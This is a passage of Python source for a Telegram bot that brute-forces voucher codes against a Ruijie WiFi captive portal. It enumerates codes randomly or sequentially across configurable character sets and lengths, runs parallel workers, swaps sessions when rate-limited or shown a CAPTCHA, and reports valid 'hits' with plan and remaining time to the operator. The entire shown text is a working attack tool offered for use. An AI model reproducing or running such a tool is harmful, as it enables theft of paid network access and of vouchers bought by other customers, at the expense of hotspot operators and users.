                    entry = None
                    while not sc.stop.is_set():
                        try:
                            if sc.status == "Offline":
                                await _wait_for_network(sc, pool)
                                continue
                            if current_code is None:
                                current_code = await get_next_code()
                                if current_code is None:
                                    if seq is not None:
                                        sc.stop.set()
                                        break
                                    await asyncio.sleep(0.5)
                                    continue
                                sc.set_current(current_code)
                            if entry is None:
                                entry = await pool.acquire()
                                if entry is None:
                                    sc.set_session(False)
                                    if not await is_network_up():
                                        sc.set_status("Offline")
                                        await _wait_for_network(sc, pool)
                                        continue
                                    await asyncio.sleep(SESSION_POLL + random.uniform(0, 0.1))
                                    continue
                                sc.set_session(True, entry.portal_base)

                            await limiter.hit()
                            status, _, _ = await client.post_voucher(
                                entry.portal_base, entry.session_id, current_code
                            )
                            if status == "SUCCESS":
                                plan, ttl = await client.get_balance(
                                    entry.portal_base, entry.session_id
                                )
                                sc.record_hit(current_code, plan, ttl)
                                await tracker.mark(current_code)
                                await advance_seq(current_code)
                                await sc.save_async()
                                current_code = None
                                await asyncio.sleep(AUTO_SLEEP)
                            elif status in ("INVALID", "EXPIRED", "UNKNOWN"):
                                await tracker.mark(current_code)
                                await advance_seq(current_code)
                                sc.record_miss()
                                await sc.save_async()
                                current_code = None
                                await asyncio.sleep(AUTO_SLEEP)
                            elif status == "NETWORK_ERROR":
                                if not await is_network_up():
                                    sc.set_status("Offline")
                                    await _wait_for_network(sc, pool)
                                    continue
                                await asyncio.sleep(1.0)
                            elif status == "RATE_LIMIT":
                                sc.set_status("Limit")
                                await pool.invalidate(entry.session_id)
                                entry = None
                                await asyncio.sleep(15)
                                sc.set_status("Active")
                            elif status in (
                                "SESSION_DEAD",
                                "CAPTCHA_REQUIRED",
                                "PARAMS_INVALID",
                                "TLS_REJECT",
                            ):
                                await pool.invalidate(entry.session_id)
                                entry = None
                            else:
                                await tracker.mark(current_code)
                                await advance_seq(current_code)
                                sc.record_miss()
                                current_code = None
                        except asyncio.CancelledError:
                            raise
                        except Exception:
                            await asyncio.sleep(0.5)

                w_tasks = [asyncio.create_task(worker_fn()) for _ in range(run_workers)]
                await asyncio.gather(*w_tasks, return_exceptions=True)

    except asyncio.CancelledError:
        pass
    finally:
        sc.stop.set()
        dash_task.cancel()
        await asyncio.gather(dash_task, return_exceptions=True)
        us["task"] = None

        summary = (
            "🛑 <b>SCAN STOPPED</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"• Tested: <b>{sc.tested:,}</b>\n"
            f"• Total Hits: <b>{len(sc.hits)}</b>\n"
            f"• Runtime: <code>{format_time(time.time() - sc.start_time)}</code>"
        )
        try:
            if us["dash_chat_id"] and us["dash_msg_id"]:
                await context.bot.edit_message_text(
                    chat_id=us["dash_chat_id"],
                    message_id=us["dash_msg_id"],
                    text=summary,
                    reply_markup=_main_menu_kb(),
                    parse_mode=ParseMode.HTML,
                )
        except Exception:
            pass
        if os.path.exists(HITS_FILE) and os.path.getsize(HITS_FILE) > 0:
            try:
                with open(HITS_FILE, "rb") as f:
                    await context.bot.send_document(
                        chat_id=uid, document=f, filename="hits.txt", caption="🎯 Hits Report"
                    )
            except Exception:
                pass


def _authorized(uid: int) -> bool:
    admins = load_admin_ids()
    if not admins:
        save_admin_id(uid)
        return True
    return uid in admins


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not _authorized(uid):
        await update.message.reply_text("⛔ Access denied.")
        return
    us = get_us(uid)
    us["awaiting"] = None
    await update.message.reply_text(
        _format_menu(us), reply_markup=_main_menu_kb(), parse_mode=ParseMode.HTML
    )


async def cmd_stop(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not _authorized(uid):
        return
    us = get_us(uid)
    if us["scan_state"]:
        us["scan_state"].stop.set()
    if us["task"] and not us["task"].done():
        us["task"].cancel()
    await update.message.reply_text("🛑 Stopping scan...", reply_markup=_main_menu_kb())


async def on_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    uid = update.effective_user.id
    if not _authorized(uid):
        return
    us = get_us(uid)
    data = query.data

    if data == "back_main":
        us["awaiting"] = None
        await query.message.edit_text(
            _format_menu(us), reply_markup=_main_menu_kb(), parse_mode=ParseMode.HTML
        )

    elif data == "menu_mode":
        kb = InlineKeyboardMarkup([
            [
                InlineKeyboardButton("NUM (0-8)", callback_data="set_m_num"),
                InlineKeyboardButton("ENG (a-z)", callback_data="set_m_eng"),
                InlineKeyboardButton("MIX", callback_data="set_m_mix"),
            ],
            [InlineKeyboardButton("⬅️ Back", callback_data="back_main")],
        ])
        await query.message.edit_text("Select Mode:", reply_markup=kb)

    elif data.startswith("set_m_"):
        us["mode"] = data.replace("set_m_", "")
        await query.message.edit_text(
            _format_menu(us), reply_markup=_main_menu_kb(), parse_mode=ParseMode.HTML
        )

    elif data == "menu_length":
        kb = InlineKeyboardMarkup([
            [
                InlineKeyboardButton("6", callback_data="set_l_6"),
                InlineKeyboardButton("7", callback_data="set_l_7"),
                InlineKeyboardButton("8", callback_data="set_l_8"),
                InlineKeyboardButton("9", callback_data="set_l_9"),
            ],
            [InlineKeyboardButton("⬅️ Back", callback_data="back_main")],
        ])
        await query.message.edit_text("Select Code Length:", reply_markup=kb)

    elif data.startswith("set_l_"):
        us["length"] = int(data.replace("set_l_", ""))
        await query.message.edit_text(
            _format_menu(us), reply_markup=_main_menu_kb(), parse_mode=ParseMode.HTML
        )

    elif data == "menu_scantype":
        kb = InlineKeyboardMarkup([
            [
                InlineKeyboardButton("RANDOM", callback_data="set_st_random"),
                InlineKeyboardButton("SEQUENTIAL", callback_data="set_st_seq"),
            ],
            [InlineKeyboardButton("⬅️ Back", callback_data="back_main")],
        ])
        await query.message.edit_text("Select Scan Type:", reply_markup=kb)

    elif data == "set_st_random":
        us["scan_kind"] = "random"
        us["seq_start"] = None
        await query.message.edit_text(
            _format_menu(us), reply_markup=_main_menu_kb(), parse_mode=ParseMode.HTML
        )

    elif data == "set_st_seq":
        us["awaiting"] = "seq_start"
        await query.message.edit_text(
            f"Enter start code ({us['length']} chars for {us['mode'].upper()}):"
        )

    elif data == "menu_workers":
        kb = InlineKeyboardMarkup([
            [
                InlineKeyboardButton(str(i), callback_data=f"set_w_{i}")
                for i in range(WORKERS_MIN, WORKERS_MAX + 1)
            ],
            [InlineKeyboardButton("⬅️ Back", callback_data="back_main")],
        ])
        await query.message.edit_text("Select Workers:", reply_markup=kb)

    elif data.startswith("set_w_"):
        us["workers"] = int(data.replace("set_w_", ""))
        await query.message.edit_text(
            _format_menu(us), reply_markup=_main_menu_kb(), parse_mode=ParseMode.HTML
        )

    elif data == "menu_custom":
        us["awaiting"] = "custom_codes"
        await query.message.edit_text(
            "Send voucher codes separated by comma, space, or new line:"
        )

    elif data == "menu_probe":
        await query.message.edit_text("🔍 Probing captive portal...")
        async with RuijieClient() as client:
            p_base, sid = await client.fetch_session_auto()
        if p_base:
            us["portal_url"] = p_base
            txt = f"✅ Portal: <code>{html.escape(p_base)}</code>\nSession: <code>{html.escape(str(sid))}</code>"
        else:
            txt = "⚠️ No captive portal detected right now."
        await query.message.edit_text(
            txt, reply_markup=_main_menu_kb(), parse_mode=ParseMode.HTML
        )

    elif data == "menu_hits":
        if os.path.exists(HITS_FILE) and os.path.getsize(HITS_FILE) > 0:
            with open(HITS_FILE, "r", encoding="utf-8") as f:
                content = f.read()[-3500:]
            await query.message.reply_text(
                f"🎯 <b>Saved Hits:</b>\n<pre>{html.escape(content)}</pre>",
                parse_mode=ParseMode.HTML,
            )
        else:
            await query.message.reply_text("No hits saved yet.")

    elif data == "start_scan":
        if us["task"] and not us["task"].done():
            await query.message.reply_text("⚠️ Scan is already running. Use /stop first.")
            return
        us["dash_chat_id"] = query.message.chat_id
        us["dash_msg_id"] = query.message.message_id
        await query.message.edit_text("🚀 Starting scan...", parse_mode=ParseMode.HTML)
        us["task"] = asyncio.create_task(_run_bot_scan(context, uid))

    elif data == "stop_scan":
        if us["scan_state"]:
            us["scan_state"].stop.set()
        if us["task"] and not us["task"].done():
            us["task"].cancel()


async def on_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not _authorized(uid):
        return
    us = get_us(uid)
    awaiting = us.get("awaiting")
    txt = (update.message.text or "").strip()

    if awaiting == "seq_start":
        charset = CODE_MODES.get(us["mode"], CODE_MODES["num"])
        if len(txt) != us["length"] or any(c not in charset for c in txt):
            await update.message.reply_text(
                f"❌ Invalid start code. Need {us['length']} chars from <code>{html.escape(charset)}</code>.",
                parse_mode=ParseMode.HTML,
            )
            return
        us["scan_kind"] = "seq"
        us["seq_start"] = txt
        us["awaiting"] = None
        await update.message.reply_text(
            _format_menu(us), reply_markup=_main_menu_kb(), parse_mode=ParseMode.HTML
        )

    elif awaiting == "custom_codes":
        codes = [c.strip() for c in re.split(r"[,\s]+", txt) if c.strip()]
        us["awaiting"] = None
        if not codes:
            await update.message.reply_text("❌ No valid codes found.")
            return
        if us["task"] and not us["task"].done():
            await update.message.reply_text("⚠️ Scan already running.")
            return
        msg = await update.message.reply_text("🚀 Starting custom code scan...")
        us["dash_chat_id"] = msg.chat_id
        us["dash_msg_id"] = msg.message_id
        us["task"] = asyncio.create_task(_run_bot_scan(context, uid, custom_codes=codes))


def main():
    start_web_server()
    token = get_bot_token()
    app = Application.builder().token(token).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    print("Bot is running...")
    app.run_polling()


if __name__ == "__main__":
    main()
